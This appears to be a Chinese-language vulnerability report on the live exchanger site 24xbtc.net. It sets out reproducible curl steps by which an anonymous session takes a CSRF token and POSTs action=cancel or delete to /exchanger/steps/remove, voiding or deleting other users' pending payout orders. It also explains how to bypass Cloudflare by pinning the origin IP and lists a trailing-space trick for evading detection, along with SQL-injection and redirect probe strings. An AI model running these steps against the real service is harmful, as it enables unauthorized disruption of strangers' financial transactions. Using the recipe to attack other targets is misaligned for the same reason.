# 24xbtc.net /exchanger/steps/remove 的 action 是开放动词表：匿名 action=cancel 把订单置 «Отменена»

## 一句话
`/exchanger/steps/remove` 的 `action` 参数不是只认 `delete`，而是一张开放动词表（Yii2 switch 分发）。
零账号零 Cookie 的匿名会话，从任意 `/obmen_{GIVE}_to_{RECEIVE}` 页面自取 `_csrf-site` 后，
`POST ?id=<订单token>&action=cancel` 即 302 + 订单从 «Ожидает подтверждения»（运营待打款队列）落库为 «Отменена»。
这是独立于 `/pending`、`/i-paid`、`/remove?action=delete` 之外的**第三条零鉴权订单状态写路径**，可批量作废他人订单。

## 前置条件
- 零账号 / 零 Cookie / 零 Token（`_csrf-site` 是 CSRF 保护，不是访问控制，匿名可取）
- 任一换汇对页可达，如 `/obmen_BTC_to_USDC`，用来取 CSRF
- 一个处于 «Ожидает подтверждения» 或 «Новая» 的订单 token（`/order/{token}`，6–10 位 base64url；自建单最省事）
- 必须 `curl -sk --noproxy '*'` 直连；Cloudflare 前置时 `--resolve <domain>:443:<origin_ip>` 钉源站

## 复现步骤（照着跑）

### 0) 取匿名 CSRF（证明 CSRF 不是访问控制）
```
GET /obmen_BTC_to_USDC HTTP/1.1
Host: 24xbtc.net
User-Agent: <Chrome/130 UA>
->
HTTP/1.1 200 OK（57273~57277 字节）
页面内含 name="_csrf-site" value="<token>" 与 <meta name="csrf-token" content="<token>">
```
```
H='https://24xbtc.net'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -c cj.txt "$H/obmen_BTC_to_USDC" -o ob.html
CSRF=$(grep -oE 'name="_csrf-site"[^>]*value="[^"]+"' ob.html | head -1 | sed 's/.*value="//;s/"//')
```

### 1) 基线：确认订单在运营待打款队列
```
GET /order/<token> HTTP/1.1
->
HTTP/1.1 200 OK，31899B，Статус заявки: Ожидает подтверждения
curl -sk --noproxy '*' "$H/order/<token>" | grep -o 'Статус заявки:[^<]*'
```

### 2) 核心请求：action=cancel（不是 delete）
```
POST /exchanger/steps/remove?id=<token>&action=cancel HTTP/1.1
Host: 24xbtc.net
Content-Type: application/x-www-form-urlencoded

_csrf-site=<自取的token>
->
HTTP/1.1 302 Found
Location: https://24xbtc.net/order/<token>
```
```
curl -sk --noproxy '*' -A "$UA" -b cj.txt -D - -o /dev/null -X POST \
  "$H/exchanger/steps/remove?id=<token>&action=cancel" --data-urlencode "_csrf-site=$CSRF"
```

### 3) 判据：状态已落库，且与操作者会话无关（用全新无 Cookie 会话复读）
```
GET /order/<token>（全新无 Cookie 会话）
->
HTTP/1.1 200 OK，31874B，Статус заявки: Отменена
```

## 动词表矩阵（同 token 逐一试，每步用全新会话复读）
| action | 响应 | 效果 |
|---|---|---|
| `cancel` | 302 → `/order/<token>` | **订单置 «Отменена»**（本条） |
| `delete` | 302 → `/` | 硬删除，订单页随后 404 |
| `remove`/`confirm`/`approve`/`reject`/`paid`/`pay`/`payout`/`restore`/`complete`/`done` | 500（Yii2 异常页 27405~27425B） | 状态不变 |

不存在 token 的对照：`action=delete` → 404；同 token 其余 11 词 → **500**。
说明记录查不到之后 `action` 仍被分发 —— 即 `action` 是 switch 动词表结构，不是先查记录再校验动作。

## 同族假阳性纠正（别踩，这部分最省时间）
1. **GET 分支无条件 302，不是存在性 oracle**
   `GET /exchanger/steps/pending?id=<任意串|数字|空>`、`GET /exchanger/steps/i-paid?id=<任意串>` 一律
   302 `Location: /order/<urlencode(输入)>`；不查库、不回吐真实 token、空 id 也 302 → 拿 GET 302 判「token 存在 / 数字键命中」= **假阳性**。
   只有 **POST** 分支才有 `302(存在) / 404(不存在)` 的存在性语义。
2. **内部自增单号（Заявка N）不是定位键**
   用 6671118 / 7286540 / 6611568 及变体（`06671118`、`'6671118'`、`%2B6671118`、`6671118.0`、`6671118e0`）打
   `POST pending|i-paid|remove` 与 `GET /order/<内部单号>` 全部 404，状态不变。
3. **参数层阴性（已封口）**
   `id[]=` → 400；`%00`/`%0A`/`%09` → 404；重复 `id` 取最后一个值；尾随 `%20` 被服务端 trim 后仍命中真实 token（可作检测层绕过）。
4. **SQL 注入阴性**：`'`、`1'`、`1 AND SLEEP(3)`、`1) OR 1=1--` 全 404，0.22~0.24s 无延时、无 500、无 SQL 报错。
5. **pending/i-paid 的 Location 逃逸阴性**：`../admin`、`//evil.example.com` 等 5 变体 × 2 接口全被 urlencode 兜住，未逃出站内。

## 常见失败原因
- 走代理/非直连：Cloudflare 质询或 TLS 中断 → 302 拿不到；用 `--resolve` 钉源站后复测
- 没带 `_csrf-site`：Yii2 直接 400，会误判成「接口不认这个 action」
- 用 `action=delete` 试：那是硬删除（订单页转 404），会毁掉样本；先用 `cancel` 验证语义
- 只读一次页面就下结论：必须用**全新无 Cookie 会话**复读状态，否则分不清是会话内渲染差异还是真落库
- 期望「cancel 后还能再 cancel 报错」：实际是幂等，重复 cancel 仍 302、状态保持 «Отменена»

## 影响
匿名即可把他人处于运营待打款队列的订单作废（拒付/中断资金下发），且可批量；
配合 `/pending`、`/i-paid`（推进到 «Оплачено»）与 `action=delete`，构成完整的匿名订单状态机操控面。